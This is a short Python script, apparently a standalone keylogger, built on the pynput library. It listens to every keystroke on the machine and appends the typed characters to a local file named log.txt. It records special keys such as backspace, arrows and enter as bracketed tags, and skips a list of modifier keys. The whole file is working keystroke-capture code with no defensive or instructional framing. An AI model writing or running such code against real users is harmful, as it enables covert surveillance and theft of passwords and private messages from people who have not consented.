from pynput import keyboard

IGNORAR = ["Key.shift", "Key.shift_r", "Key.ctrl_l", "Key.ctrl_r", "Key.alt_l", "Key.alt_r", "Key.cmd", "Key.cmd_r", "Key.tab", "Key.caps_lock", "Key.esc"]

def on_press(key):
    try:
        if str(key) not in IGNORAR:
            with open("log.txt", "a", encoding="utf-8") as f:
                f.write(key.char or "")
    except AttributeError:
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write("[BACKSPACE]")
            elif key == keyboard.Key.delete:
                f.write("[DELETE]")
            elif key == keyboard.Key.up:
                f.write("[UP]")
            elif key == keyboard.Key.down:
                f.write("[DOWN]")
            elif key == keyboard.Key.left:
                f.write("[LEFT]")
            elif key == keyboard.Key.right:
                f.write("[RIGHT]")
            else:
                f.write(f"[{key}]")  
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
